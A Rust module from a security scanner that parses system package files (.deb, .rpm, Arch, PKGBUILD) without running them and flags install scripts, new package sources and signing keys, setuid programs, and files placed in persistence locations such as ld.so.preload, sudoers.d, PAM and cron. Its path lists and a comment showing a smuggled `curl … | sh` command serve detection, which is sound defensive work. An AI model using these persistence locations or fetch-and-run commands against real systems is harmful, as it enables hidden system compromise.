//! System package files read without installing them (DP-08, DP-09, DP-11,
//! DP-17): `.deb`, `.rpm`, built Arch packages, PKGBUILDs and AppImages.
//! Everything is parsed here: no dpkg, rpm, makepkg or package code runs.
//! Install scripts go through the same line rules as install receipts.
use crate::{
    checks::{
        archive::{self, file_digest, Entry, Group, Kind as EntryKind, Want},
        receipt, shell,
    },
    limits::{self, Budget},
    model::{Report, Severity, SkipReason},
    runner::Cancel,
    store::{read_file, Store, MAX_INPUT},
};
use anyhow::{bail, Context, Result};
use regex::Regex;
use serde::Deserialize;
use std::{
    fs::File,
    io::{Read, Seek, SeekFrom},
    path::Path,
    sync::LazyLock,
};

/// Install scripts and control files are read up to this size.
const MAX_SCRIPT: u64 = 1024 * 1024;
/// Files listed from one package, as for archives.
const MAX_FILES: usize = 100_000;
/// Script text shown in a finding; the rest is counted.
const SHOWN_LINES: usize = 60;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Kind {
    Deb,
    Rpm,
    Arch,
    Pkgbuild,
    AppImage,
}

pub fn kind_of(path: &Path) -> Option<Kind> {
    let name = path
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    if name == "PKGBUILD" {
        return Some(Kind::Pkgbuild);
    }
    let mut head = [0u8; 24];
    let n = File::open(path).and_then(|mut f| f.read(&mut head)).ok()?;
    let head = &head[..n];
    if head.starts_with(b"!<arch>\ndebian-binary") {
        Some(Kind::Deb)
    } else if head.starts_with(&[0xed, 0xab, 0xee, 0xdb]) {
        Some(Kind::Rpm)
    } else if head.starts_with(b"\x7fELF") && head.get(8..11) == Some(b"AI\x02") {
        Some(Kind::AppImage)
    } else if [".pkg.tar.zst", ".pkg.tar.xz", ".pkg.tar.gz"]
        .iter()
        .any(|s| name.ends_with(s))
    {
        Some(Kind::Arch)
    } else {
        None
    }
}

pub fn inspect(store: &Store, path: &Path, stop: &Cancel) -> Result<Report> {
    let r = match kind_of(path) {
        Some(Kind::Pkgbuild) => pkgbuild(path)?,
        Some(Kind::AppImage) => appimage(path)?,
        Some(kind) => {
            let mut r = Report::new("Package file", path.display());
            r.sha256 = Some(file_digest(path)?);
            let p = match kind {
                Kind::Deb => deb(path, stop)?,
                Kind::Rpm => rpm(path)?,
                _ => arch(path, stop)?,
            };
            let files = p.files.iter().filter(|f| f.kind != EntryKind::Dir).count();
            r.coverage.checked(format!(
                "{} and {} ({})",
                count(files, "file"),
                count(p.scripts.len(), "install script"),
                p.format
            ));
            r.coverage.push(notes().into());
            if let Some(why) = &p.truncated {
                r.coverage
                    .skip("Later files", SkipReason::LimitReached, why.clone());
            }
            for s in p.scripts.iter().filter(|s| s.unread) {
                r.coverage.skip(
                    format!("The {} script", s.phase),
                    SkipReason::Unreadable,
                    s.text.clone(),
                );
            }
            r.details = p.identity();
            assess(&mut r, &p);
            r
        }
        None => bail!("Not a .deb, .rpm, Arch package, PKGBUILD or AppImage"),
    };
    store.save(&r)?;
    Ok(r)
}

fn count(n: usize, what: &str) -> String {
    format!("{n} {what}{}", if n == 1 { "" } else { "s" })
}

pub fn notes() -> &'static str {
    "Reads the package's description, file list and install scripts without installing it or running anything. Script rules are static: a script that downloads or decodes more code is reported, but what that code does is not. A signature, when present, is noted, not verified."
}

#[derive(Debug, Clone, Deserialize)]
pub struct Script {
    /// preinst, %post, .INSTALL, ...
    pub phase: String,
    pub text: String,
    /// The package has this script but its text was not read; `text` says why.
    #[serde(default)]
    pub unread: bool,
}

impl Script {
    fn read(phase: &str, text: String) -> Self {
        Self {
            phase: phase.into(),
            text,
            unread: false,
        }
    }
    /// A script the package runs whose text was not read: too large, or a
    /// link to another member. It still counts as an install script.
    fn unread(phase: &str, entry: &Entry, max: u64) -> Self {
        let text = match entry.kind {
            EntryKind::File => format!(
                "{} bytes, more than the {} read of an install script; its text was not read.",
                entry.size,
                limits::size(max)
            ),
            EntryKind::Hardlink | EntryKind::Symlink if !entry.target.is_empty() => {
                format!("A link to {}; its text was not read.", entry.target)
            }
            _ => "Not a regular file; its text was not read.".into(),
        };
        Self {
            phase: phase.into(),
            text,
            unread: true,
        }
    }
}

/// What a package file says about itself and what installing it would do.
#[derive(Debug, Default, Deserialize)]
pub struct Package {
    pub format: String,
    pub name: String,
    #[serde(default)]
    pub version: String,
    #[serde(default)]
    pub maintainer: String,
    #[serde(default)]
    pub homepage: String,
    #[serde(default)]
    pub scripts: Vec<Script>,
    /// Paths are absolute, as installed.
    #[serde(default)]
    pub files: Vec<Entry>,
    /// rpm: the file carries a signature (not checked here).
    #[serde(default)]
    pub signed: Option<bool>,
    #[serde(default)]
    pub truncated: Option<String>,
}

impl Package {
    fn identity(&self) -> String {
        let mut out = format!("Package: {} {}", self.name, self.version);
        for (label, value) in [
            ("Maintainer", &self.maintainer),
            ("Homepage", &self.homepage),
        ] {
            if !value.is_empty() {
                out.push_str(&format!("\n{label}: {value}"));
            }
        }
        if let Some(signed) = self.signed {
            out.push_str(if signed {
                "\nSignature: present (rpm -K checks it against the keys you trust)"
            } else {
                "\nSignature: none"
            });
        }
        out
    }
}

/// Places where an installed file adds a package source, trusts a key, runs at
/// boot or login, or changes how people sign in.
const SOURCE_PATHS: &[&str] = &[
    "/etc/apt/sources.list",
    "/etc/apt/sources.list.d/",
    "/etc/yum.repos.d/",
    "/etc/zypp/repos.d/",
    "/etc/pacman.conf",
    "/etc/pacman.d/",
];
const KEY_PATHS: &[&str] = &[
    "/etc/apt/trusted.gpg",
    "/etc/apt/trusted.gpg.d/",
    "/etc/apt/keyrings/",
    "/usr/share/keyrings/",
    "/etc/pki/rpm-gpg/",
    "/usr/share/pacman/keyrings/",
];
const STARTUP_PATHS: &[&str] = &[
    "/etc/cron.d/",
    "/etc/cron.hourly/",
    "/etc/cron.daily/",
    "/etc/cron.weekly/",
    "/etc/cron.monthly/",
    "/etc/crontab",
    "/var/spool/cron/",
    "/etc/systemd/system/",
    "/etc/systemd/user/",
    "/usr/lib/systemd/system/",
    "/usr/lib/systemd/user/",
    "/lib/systemd/system/",
    "/etc/xdg/autostart/",
    "/etc/profile.d/",
    "/etc/environment",
    "/etc/ld.so.preload",
    "/etc/ld.so.conf.d/",
    "/etc/sudoers.d/",
    "/etc/pam.d/",
    "/etc/security/",
    "/etc/udev/rules.d/",
    "/usr/lib/udev/rules.d/",
    "/lib/udev/rules.d/",
    "/etc/modules-load.d/",
];
const USER_PATHS: &[&str] = &["/home/", "/root/", "/tmp/", "/var/tmp/", "/dev/shm/"];

fn under(path: &str, places: &[&str]) -> bool {
    places.iter().any(|p| {
        if p.ends_with('/') {
            path.starts_with(p) && path.len() > p.len()
        } else {
            path == *p
        }
    })
}

static SOURCE_LINE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(sources\.list\.d/|Dir::Etc::source(list|parts)|yum\.repos\.d/|zypp/repos\.d/|\badd-apt-repository\b|config-manager\s+(--add-repo|addrepo)|\bzypper\s+(ar|addrepo)\b)")
        .expect("valid regex")
});
static KEY_LINE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(\bapt-key\s+add\b|Dir::Etc::trusted(parts)?|\brpm(keys)?\s+--import\b|trusted\.gpg|/usr/share/keyrings/|/etc/apt/keyrings/|/etc/pki/rpm-gpg/|\bpacman-key\s+(--add|-a|--lsign-key)\b)")
        .expect("valid regex")
});

pub fn assess(r: &mut Report, p: &Package) {
    let mut sources = Group::default();
    let mut keys = Group::default();
    let mut setuid = Group::default();
    let mut startup = Group::default();
    let mut user = Group::default();
    for s in &p.scripts {
        let lines: Vec<&str> = s.text.lines().collect();
        let mut shown = lines
            .iter()
            .take(SHOWN_LINES)
            .copied()
            .collect::<Vec<_>>()
            .join("\n");
        if lines.len() > SHOWN_LINES {
            shown.push_str(&format!("\n… {} more lines", lines.len() - SHOWN_LINES));
        }
        r.add(
            "pkg.install-script",
            Severity::Review,
            &format!("{} runs a {} script as root", p.name, s.phase),
            shown,
            "Read the script before installing. It runs with full control of the system, and a signature only says who built the package.",
        );
        let name = format!("{} {} script", p.name, s.phase);
        for (_, f) in receipt::line_findings(&name, &s.text) {
            r.findings.push(f);
        }
        for (n, line) in lines.iter().enumerate() {
            if line.trim_start().starts_with('#') {
                continue;
            }
            let at = || format!("{} script, line {}: {}", s.phase, n + 1, line.trim());
            if SOURCE_LINE.is_match(line) {
                sources.push(at());
            }
            if KEY_LINE.is_match(line) {
                keys.push(at());
            }
        }
    }
    for f in &p.files {
        if f.kind == EntryKind::Dir {
            continue;
        }
        let path = f.name.as_str();
        if under(path, SOURCE_PATHS) {
            sources.push(format!("installs {path}"));
        }
        if under(path, KEY_PATHS) {
            keys.push(format!("installs {path}"));
        }
        if f.kind == EntryKind::File && f.mode & 0o6000 != 0 {
            let bit = if f.mode & 0o4000 != 0 {
                "setuid"
            } else {
                "setgid"
            };
            setuid.push(format!("{path} ({bit})"));
        }
        if under(path, STARTUP_PATHS) {
            startup.push(path.to_string());
        }
        if under(path, USER_PATHS) {
            user.push(path.to_string());
        }
    }
    let groups = [
        (user, "pkg.user-path", Severity::High,
            "The package puts files in home or temporary folders",
            "Packages install into system folders; files placed in a home folder or /tmp are outside what a package manager tracks. Do not install it unless the vendor explains why."),
        (sources, "pkg.adds-source", Severity::Review,
            "Installing it adds a package source",
            "Updates for this and other packages can then come from that source. Check it is the vendor's own, and see Protect > Updates > Package sources after installing."),
        (keys, "pkg.adds-key", Severity::Review,
            "Installing it trusts a new signing key",
            "Packages signed with this key will install without a warning. Check the key belongs to the vendor, and that apt sources using it say signed-by."),
        (setuid, "pkg.setuid", Severity::Review,
            "The package installs programs that run with raised privileges",
            "A setuid or setgid program runs with its owner's rights whoever starts it. Check the package is meant to need it."),
        (startup, "pkg.startup-path", Severity::Review,
            "The package installs files that run at boot or login, or change how people sign in",
            "Services, timers, cron jobs, login scripts, PAM and sudo rules take effect without anything being opened. Check each one is expected for this package."),
    ];
    for (group, rule, severity, summary, action) in groups {
        if !group.0.is_empty() {
            r.add(rule, severity, summary, group.evidence(), action);
        }
    }
    r.findings.sort_by_key(|f| std::cmp::Reverse(f.severity));
}

/// Install-time absolute path from an archive member name like `./usr/bin/x`.
/// Empty and `.` components are dropped, as the package manager drops them, so
/// `.//etc/./cron.d/x` is matched as `/etc/cron.d/x`.
fn absolute(name: &str) -> String {
    let parts: Vec<&str> = name
        .split('/')
        .filter(|p| !p.is_empty() && *p != ".")
        .collect();
    format!("/{}", parts.join("/"))
}

/// `ar` members as (name, offset, size).
fn ar_members(file: &mut File) -> Result<Vec<(String, u64, u64)>> {
    let len = file.metadata()?.len();
    let mut out = vec![];
    let mut at = 8;
    while at + 60 <= len && out.len() < 64 {
        let mut header = [0u8; 60];
        file.seek(SeekFrom::Start(at))?;
        file.read_exact(&mut header)?;
        if &header[58..60] != b"`\n" {
            bail!("The .deb is damaged: bad ar header at byte {at}");
        }
        let name = String::from_utf8_lossy(&header[..16])
            .trim_end()
            .trim_end_matches('/')
            .to_string();
        let size: u64 = String::from_utf8_lossy(&header[48..58])
            .trim()
            .parse()
            .context("The .deb is damaged: bad ar member size")?;
        let data = at + 60;
        if data.checked_add(size).is_none_or(|end| end > len) {
            bail!("The .deb is damaged: {name} runs past the end of the file");
        }
        out.push((name, data, size));
        at = data + size + size % 2;
    }
    Ok(out)
}

/// A control member's name as tar writes it: `./postinst`, `.//postinst` and
/// `././postinst` are all `postinst`.
fn control_name(name: &str) -> String {
    name.split('/')
        .filter(|p| !p.is_empty() && *p != ".")
        .collect::<Vec<_>>()
        .join("/")
}

/// The control members dpkg reads: the description and the maintainer scripts.
const DEB_MEMBERS: [&str; 7] = [
    "control", "preinst", "postinst", "prerm", "postrm", "config", "triggers",
];

const DEB_CONTROL: Want = Want {
    entry: |name| DEB_MEMBERS.contains(&control_name(name).as_str()),
    names: Vec::new(),
    max: MAX_SCRIPT,
};
const NOTHING: Want = Want {
    entry: |_| false,
    names: Vec::new(),
    max: 0,
};

/// RFC 822-style fields: deb `control`, one per line, continuation lines skipped.
fn field<'a>(text: &'a str, key: &str) -> &'a str {
    text.lines()
        .find_map(|l| l.strip_prefix(key).and_then(|v| v.strip_prefix(':')))
        .map(str::trim)
        .unwrap_or("")
}

fn deb(path: &Path, stop: &Cancel) -> Result<Package> {
    let mut file = File::open(path)?;
    let members = ar_members(&mut file)?;
    let mut p = Package {
        format: "deb".into(),
        ..Default::default()
    };
    let control = members
        .iter()
        .find(|m| m.0.starts_with("control.tar"))
        .context("The .deb has no control archive")?;
    let control = archive::list_part(path, control.1, control.2, stop, &DEB_CONTROL)
        .context("Cannot list the .deb's control archive")?;
    // Scripts that were not read are reported one by one (`Script::unread`).
    let control_limit = control.truncated;
    for e in control.entries {
        let name = control_name(&e.name);
        if !DEB_MEMBERS.contains(&name.as_str()) || e.kind == EntryKind::Dir {
            continue;
        }
        match (name.as_str(), &e.content) {
            ("control", Some(text)) => {
                p.name = field(text, "Package").into();
                p.version = field(text, "Version").into();
                p.maintainer = field(text, "Maintainer").into();
                p.homepage = field(text, "Homepage").into();
            }
            ("control", None) => {}
            (phase, Some(text)) => p.scripts.push(Script::read(phase, text.clone())),
            // Not kept: too large, or a link dpkg would follow to another member.
            (phase, None) => p.scripts.push(Script::unread(phase, &e, MAX_SCRIPT)),
        }
    }
    let data = members
        .iter()
        .find(|m| m.0.starts_with("data.tar"))
        .context("The .deb has no data archive")?;
    let listing = archive::list_part(path, data.1, data.2, stop, &NOTHING)
        .context("Cannot list the .deb's data archive")?;
    p.truncated = listing.truncated.or(control_limit);
    p.files = listing
        .entries
        .into_iter()
        .map(|mut e| {
            e.name = absolute(&e.name);
            e
        })
        .filter(|e| e.name != "/")
        .collect();
    Ok(p)
}

const ARCH_META: Want = Want {
    entry: |name| name == ".PKGINFO" || name == ".INSTALL",
    names: Vec::new(),
    max: MAX_SCRIPT,
};

fn arch(path: &Path, stop: &Cancel) -> Result<Package> {
    let format = archive::format_of(path).context("Not a compressed tar archive")?;
    let listing = archive::list_with(path, format, stop, &ARCH_META)?;
    let mut p = Package {
        format: "pacman".into(),
        // An .INSTALL that was not read is reported as such (`Script::unread`).
        truncated: listing.truncated,
        ..Default::default()
    };
    for mut e in listing.entries {
        let meta = e.name.starts_with('.') && !e.name.contains('/');
        if !meta {
            e.name = absolute(&e.name);
            p.files.push(e);
            continue;
        }
        match (e.name.as_str(), e.content.take()) {
            (".PKGINFO", Some(text)) => {
                let get = |key: &str| {
                    text.lines()
                        .find_map(|l| l.strip_prefix(key)?.trim_start().strip_prefix('='))
                        .map(|v| v.trim().to_string())
                        .unwrap_or_default()
                };
                p.name = get("pkgname");
                p.version = get("pkgver");
                p.maintainer = get("packager");
                p.homepage = get("url");
            }
            (".INSTALL", Some(text)) => p.scripts.push(Script::read(".INSTALL", text)),
            (".INSTALL", None) if e.kind != EntryKind::Dir => {
                p.scripts.push(Script::unread(".INSTALL", &e, MAX_SCRIPT))
            }
            _ => {}
        }
    }
    Ok(p)
}

/// One rpm header: tag -> (type, offset, count) and the data store after it.
struct Header {
    index: Vec<(u32, u32, u32, u32)>,
    store: Vec<u8>,
}

fn be32(b: &[u8], at: usize) -> Option<u32> {
    Some(u32::from_be_bytes(b.get(at..at + 4)?.try_into().ok()?))
}

impl Header {
    /// Reads a header at the file's current position; returns it and its size.
    fn read(file: &mut File) -> Result<(Header, u64)> {
        let mut intro = [0u8; 16];
        file.read_exact(&mut intro)?;
        if intro[..3] != [0x8e, 0xad, 0xe8] {
            bail!("The .rpm is damaged: bad header magic");
        }
        let count = be32(&intro, 8).unwrap_or(0) as u64;
        let size = be32(&intro, 12).unwrap_or(0) as u64;
        if count > 100_000 || size > 64 * 1024 * 1024 {
            bail!("The .rpm header is implausibly large");
        }
        // Nothing is allocated for a header the file is too short to hold.
        let left = file
            .metadata()?
            .len()
            .saturating_sub(file.stream_position()?);
        if count * 16 + size > left {
            bail!("The .rpm is damaged: its header runs past the end of the file");
        }
        let mut index = vec![0u8; (count * 16) as usize];
        file.read_exact(&mut index)?;
        let mut store = vec![0u8; size as usize];
        file.read_exact(&mut store)?;
        let index = index
            .as_chunks::<16>()
            .0
            .iter()
            .map(|e| {
                (
                    be32(e, 0).unwrap_or(0),
                    be32(e, 4).unwrap_or(0),
                    be32(e, 8).unwrap_or(0),
                    be32(e, 12).unwrap_or(0),
                )
            })
            .collect();
        Ok((Header { index, store }, 16 + count * 16 + size))
    }
    fn has(&self, tag: u32) -> bool {
        self.index.iter().any(|e| e.0 == tag)
    }
    fn entry(&self, tag: u32) -> Option<(u32, usize, usize)> {
        self.index
            .iter()
            .find(|e| e.0 == tag)
            .map(|e| (e.1, e.2 as usize, e.3 as usize))
    }
    /// STRING, STRING_ARRAY and I18NSTRING values, NUL-separated.
    fn strings(&self, tag: u32) -> Vec<String> {
        let Some((kind, offset, count)) = self.entry(tag) else {
            return vec![];
        };
        if !matches!(kind, 6 | 8 | 9) {
            return vec![];
        }
        let count = if kind == 6 { 1 } else { count };
        self.store
            .get(offset..)
            .unwrap_or_default()
            .split(|b| *b == 0)
            .take(count.min(1_000_000))
            .map(|s| String::from_utf8_lossy(s).into_owned())
            .collect()
    }
    fn string(&self, tag: u32) -> String {
        self.strings(tag).into_iter().next().unwrap_or_default()
    }
    /// INT16 and INT32 arrays.
    fn ints(&self, tag: u32) -> Vec<u32> {
        let Some((kind, offset, count)) = self.entry(tag) else {
            return vec![];
        };
        let width = match kind {
            3 => 2,
            4 => 4,
            _ => return vec![],
        };
        let Some(bytes) = self
            .store
            .get(offset..offset.saturating_add(count.saturating_mul(width)))
        else {
            return vec![];
        };
        bytes
            .chunks_exact(width)
            .map(|c| {
                if width == 2 {
                    u16::from_be_bytes([c[0], c[1]]) as u32
                } else {
                    u32::from_be_bytes([c[0], c[1], c[2], c[3]])
                }
            })
            .collect()
    }
}

/// Script tags and the interpreter tags that go with them.
const RPM_SCRIPTS: &[(&str, u32, u32)] = &[
    ("%pretrans", 1151, 1153),
    ("%pre", 1023, 1085),
    ("%post", 1024, 1086),
    ("%preun", 1025, 1087),
    ("%postun", 1026, 1088),
    ("%posttrans", 1152, 1154),
    // rpm 4.20: at the start and end of a transaction that removes the package.
    ("%preuntrans", 5103, 5105),
    ("%postuntrans", 5104, 5106),
];

fn rpm(path: &Path) -> Result<Package> {
    let mut file = File::open(path)?;
    // A 96-byte lead, the signature header padded to 8 bytes, then the header.
    file.seek(SeekFrom::Start(96))?;
    let (signature, size) = Header::read(&mut file)?;
    file.seek(SeekFrom::Start(96 + size.div_ceil(8) * 8))?;
    let (h, _) = Header::read(&mut file)?;
    let mut p = Package {
        format: "rpm".into(),
        name: h.string(1000),
        version: format!("{}-{}", h.string(1001), h.string(1002)),
        maintainer: [h.string(1011), h.string(1015)]
            .into_iter()
            .filter(|s| !s.is_empty())
            .collect::<Vec<_>>()
            .join(", "),
        homepage: h.string(1020),
        // RSA, DSA, PGP, GPG and OpenPGP signature tags.
        signed: Some(
            [267, 268, 278, 1002, 1005]
                .iter()
                .any(|t| signature.has(*t)),
        ),
        ..Default::default()
    };
    for (phase, body, program) in RPM_SCRIPTS {
        let text = h.string(*body);
        let program = h.strings(*program).join(" ");
        if !text.trim().is_empty() {
            p.scripts.push(Script::read(phase, text));
        } else if !program.is_empty() {
            p.scripts
                .push(Script::read(phase, format!("(runs {program})")));
        }
    }
    for (tag, phase) in [
        (1065, "trigger"),
        (5066, "file trigger"),
        (5076, "transaction file trigger"),
    ] {
        for text in h.strings(tag).into_iter().filter(|t| !t.trim().is_empty()) {
            p.scripts.push(Script::read(phase, text));
        }
    }
    let modes = h.ints(1030);
    let links = h.strings(1036);
    // Each name is a directory plus a base name, and one directory may serve
    // every file, so names are charged before they are built, not by the header.
    let mut budget = Budget::new(limits::MAX_NAMES);
    let mut fits = |len: usize, i: usize, p: &mut Package| {
        let target = links.get(i).map_or(0, String::len);
        if i >= MAX_FILES {
            p.truncated = Some(format!("Stopped after {MAX_FILES} files."));
            false
        } else if !budget.take((len + target) as u64) {
            p.truncated = Some(format!(
                "Stopped after {} of file names and link targets.",
                limits::size(limits::MAX_NAMES)
            ));
            false
        } else {
            true
        }
    };
    let mut names: Vec<String> = vec![];
    if h.has(1117) {
        let dirs = h.strings(1118);
        let index = h.ints(1116);
        for (i, base) in h.strings(1117).into_iter().enumerate() {
            let dir = match index.get(i) {
                Some(d) => dirs.get(*d as usize).with_context(|| {
                    format!(
                        "The .rpm is damaged: file {} names directory {d} of {}",
                        i + 1,
                        dirs.len()
                    )
                })?,
                None => "",
            };
            if !fits(dir.len() + base.len(), i, &mut p) {
                break;
            }
            names.push(format!("{dir}{base}"));
        }
    } else {
        for (i, name) in h.strings(1027).into_iter().enumerate() {
            if !fits(name.len(), i, &mut p) {
                break;
            }
            names.push(name);
        }
    }
    p.files = names
        .into_iter()
        .enumerate()
        .map(|(i, name)| {
            let mode = modes.get(i).copied().unwrap_or(0);
            Entry {
                name,
                kind: match mode & 0o170000 {
                    0o040000 => EntryKind::Dir,
                    0o120000 => EntryKind::Symlink,
                    0o020000 | 0o060000 => EntryKind::Device,
                    0o010000 => EntryKind::Fifo,
                    _ => EntryKind::File,
                },
                target: links.get(i).cloned().unwrap_or_default(),
                mode,
                size: 0,
                content: None,
            }
        })
        .collect();
    Ok(p)
}

/// Bash arrays such as `source=(...)`, read as text: name -> words. Quoting is
/// honoured; variables are left as written.
fn arrays(text: &str) -> Vec<(String, Vec<String>)> {
    static START: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"(?m)^\s*([A-Za-z_][A-Za-z0-9_]*)=\(").expect("valid regex"));
    let mut out = vec![];
    // Where the last array ended: a match inside it is not an assignment, and
    // skipping it keeps an unclosed array from being read to the end once per line.
    let mut done = 0;
    for cap in START.captures_iter(text) {
        let whole = cap.get(0).unwrap();
        if whole.start() < done {
            continue;
        }
        let name = cap[1].to_string();
        let body = &text[whole.end()..];
        let mut words = vec![];
        let mut word = String::new();
        let mut quote = None;
        let mut chars = body.chars();
        let mut comment = false;
        done = text.len();
        while let Some(c) = chars.next() {
            if comment {
                comment = c != '\n';
                continue;
            }
            match (quote, c) {
                (None, ')') => {
                    done = text.len() - chars.as_str().len();
                    break;
                }
                (None, '#') if word.is_empty() => comment = true,
                (None, '\'' | '"') => quote = Some(c),
                (Some(q), c) if c == q => quote = None,
                (None, '\\') | (Some('"'), '\\') => {
                    if let Some(next) = chars.next() {
                        if next != '\n' {
                            word.push(next);
                        }
                    }
                }
                (None, c) if c.is_whitespace() => {
                    if !word.is_empty() {
                        words.push(std::mem::take(&mut word));
                    }
                }
                (_, c) => word.push(c),
            }
        }
        if !word.is_empty() {
            words.push(word);
        }
        out.push((name, words));
    }
    out
}

/// A scalar assignment such as `install=foo.install`.
fn scalar(text: &str, key: &str) -> Option<String> {
    text.lines().find_map(|l| {
        let v = l.trim_start().strip_prefix(key)?.strip_prefix('=')?;
        let v = v.split('#').next().unwrap_or("").trim();
        Some(v.trim_matches(['\'', '"']).to_string()).filter(|v| !v.is_empty())
    })
}

const SUMS: &[&str] = &[
    "cksums",
    "md5sums",
    "sha1sums",
    "sha224sums",
    "sha256sums",
    "sha384sums",
    "sha512sums",
    "b2sums",
];

fn vcs(source: &str) -> bool {
    let url = source.split_once("::").map_or(source, |(_, u)| u);
    ["git+", "svn+", "hg+", "bzr+", "fossil+"]
        .iter()
        .any(|p| url.starts_with(p))
}

/// Variables a PKGBUILD's metadata can name, such as `install=$pkgname.install`.
fn expand(text: &str, value: &str) -> String {
    let mut out = value.to_string();
    for key in ["pkgbase", "pkgname", "pkgver", "pkgrel"] {
        if let Some(v) = scalar(text, key) {
            out = out
                .replace(&format!("${{{key}}}"), &v)
                .replace(&format!("${key}"), &v);
        }
    }
    out
}

/// Metadata that is data, not code: package lists, checksums, descriptions.
const METADATA: &[&str] = &[
    "pkgname",
    "pkgbase",
    "pkgver",
    "pkgrel",
    "epoch",
    "pkgdesc",
    "url",
    "license",
    "arch",
    "groups",
    "depends",
    "makedepends",
    "checkdepends",
    "optdepends",
    "provides",
    "conflicts",
    "replaces",
    "backup",
    "options",
    "install",
    "changelog",
    "noextract",
    "validpgpkeys",
    "source",
    "cksums",
    "md5sums",
    "sha1sums",
    "sha224sums",
    "sha256sums",
    "sha384sums",
    "sha512sums",
    "b2sums",
];

/// Where the shell word (or array) assigned at `start` ends, the way bash reads
/// it: quotes and backslashes are honoured, an array runs to its closing `)`,
/// and a scalar ends at unquoted whitespace or `;`, `&` or `|`.
fn value_end(text: &str, start: usize) -> usize {
    let b = text.as_bytes();
    let (mut i, mut depth, mut quote) = (start, 0usize, None::<u8>);
    while i < b.len() {
        let c = b[i];
        match quote {
            Some(b'"') if c == b'\\' => i += 1,
            Some(q) if c == q => quote = None,
            Some(_) => {}
            None => match c {
                b'\\' => i += 1,
                b'\'' | b'"' => quote = Some(c),
                b'(' if depth > 0 || i == start => depth += 1,
                b')' if depth > 0 => {
                    depth -= 1;
                    if depth == 0 {
                        return i + 1;
                    }
                }
                b'#' if depth > 0 && b[i - 1].is_ascii_whitespace() => {
                    while i < b.len() && b[i] != b'\n' {
                        i += 1;
                    }
                    continue;
                }
                b';' | b'&' | b'|' if depth == 0 => return i,
                c if depth == 0 && c.is_ascii_whitespace() => return i,
                _ => {}
            },
        }
        i += 1;
    }
    b.len()
}

/// The PKGBUILD with metadata assignments removed, newlines kept so line numbers
/// stay right, so the installer rules see only what runs. Only the assigned value
/// goes: `pkgdesc="x"; curl … | sh` keeps its command, and a value that runs a
/// command itself (`$(…)` or backticks) is kept whole.
fn code(text: &str) -> String {
    static ASSIGN: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"(?m)^[ \t]*([A-Za-z_][A-Za-z0-9_]*)\+?=").expect("valid regex")
    });
    let mut out = String::with_capacity(text.len());
    let mut at = 0;
    // The end of the last value looked at, kept or not, so no part of the text
    // is scanned for a value's end twice.
    let mut seen = 0;
    for cap in ASSIGN.captures_iter(text) {
        let m = cap.get(0).expect("whole match");
        let base = cap[1].split('_').next().unwrap_or("");
        if m.start() < seen || !METADATA.contains(&base) {
            continue;
        }
        let end = value_end(text, m.end());
        seen = end;
        let value = &text[m.end()..end];
        if value.contains("$(") || value.contains('`') {
            continue;
        }
        out.push_str(&text[at..m.start()]);
        out.extend(text[m.start()..end].chars().filter(|c| *c == '\n'));
        at = end;
    }
    out.push_str(&text[at..]);
    out
}

/// The PKGBUILD rules over its text and, when given, its install file.
pub fn assess_pkgbuild(r: &mut Report, text: &str, install: Option<(&str, &str)>) {
    let scan = shell::analyze_content(&code(text));
    // Removing and installing under $pkgdir or $srcdir is what packaging is.
    let packaging = |f: &crate::model::Finding| {
        matches!(f.rule.as_str(), "shell.delete" | "shell.persistence")
            && (f.evidence.contains("pkgdir") || f.evidence.contains("srcdir"))
    };
    for mut f in scan.findings.into_iter().filter(|f| !packaging(f)) {
        f.evidence = format!("PKGBUILD, {}", f.evidence.replacen("Line", "line", 1));
        r.findings.push(f);
    }
    r.errors.extend(scan.errors);
    // As bash reads it, the last assignment of each array is the one that counts;
    // that also keeps the pairing below linear in the number of arrays.
    let arrays: std::collections::BTreeMap<String, Vec<String>> =
        arrays(text).into_iter().collect();
    let mut skipped = Group::default();
    for (name, sources) in arrays.iter().filter(|(n, _)| n.starts_with("source")) {
        let suffix = &name["source".len()..];
        for (sums, values) in SUMS
            .iter()
            .filter_map(|s| arrays.get_key_value(&format!("{s}{suffix}")))
        {
            for (source, sum) in sources.iter().zip(values) {
                let signature = [".sig", ".asc", ".sign", ".gpg"]
                    .iter()
                    .any(|e| source.ends_with(e));
                if sum == "SKIP" && source.contains("://") && !vcs(source) && !signature {
                    skipped.push(format!("{source} ({sums} is SKIP)"));
                }
            }
        }
    }
    if !skipped.0.is_empty() {
        r.add(
            "pkgbuild.skip-checksum",
            Severity::Review,
            "A download is not checked against a checksum",
            skipped.evidence(),
            "SKIP means makepkg builds with whatever the server returns that day. Ask the maintainer for a real checksum, or check the file yourself before building.",
        );
    }
    if let Some((name, script)) = install {
        let p = Package {
            name: scalar(text, "pkgname").unwrap_or_else(|| "The package".into()),
            scripts: vec![Script::read(name, script.into())],
            ..Default::default()
        };
        assess(r, &p);
    }
    r.findings.sort_by_key(|f| std::cmp::Reverse(f.severity));
}

fn pkgbuild(path: &Path) -> Result<Report> {
    let bytes = read_file(path, MAX_INPUT)?;
    let text = String::from_utf8_lossy(&bytes).into_owned();
    let mut r = Report::new("PKGBUILD check", path.display());
    r.sha256 = Some(crate::store::digest(&bytes));
    r.coverage.checked("PKGBUILD");
    let install = scalar(&text, "install").map(|i| expand(&text, &i));
    let mut script = None;
    if let Some(name) = &install {
        let file = name.trim_start_matches("./");
        // makepkg takes the install file from the PKGBUILD's own folder; a name
        // that leaves it (../x, /etc/x, a/b) is not read, so nothing outside
        // the folder can be pulled into the report.
        let result = if file.contains('/') || file == ".." || file.is_empty() {
            Err(anyhow::anyhow!(
                "install= names a file outside the PKGBUILD's folder; it was not read."
            ))
        } else {
            read_file(&path.with_file_name(file), MAX_SCRIPT)
        };
        match result {
            Ok(b) => {
                r.coverage.checked(name.clone());
                script = Some((name.clone(), String::from_utf8_lossy(&b).into_owned()));
            }
            Err(e) => r
                .coverage
                .skip(name.clone(), SkipReason::Unreadable, format!("{e:#}")),
        }
    }
    r.coverage.push("Reads the PKGBUILD as text; makepkg is not run and the file is not sourced, so values built at run time are not resolved. Files listed in source= are not downloaded.".into());
    assess_pkgbuild(
        &mut r,
        &text,
        script.as_ref().map(|(n, t)| (n.as_str(), t.as_str())),
    );
    r.details = crate::model::clean(&text);
    Ok(r)
}

/// ELF sections by name, as (name, bytes), for the few an AppImage uses.
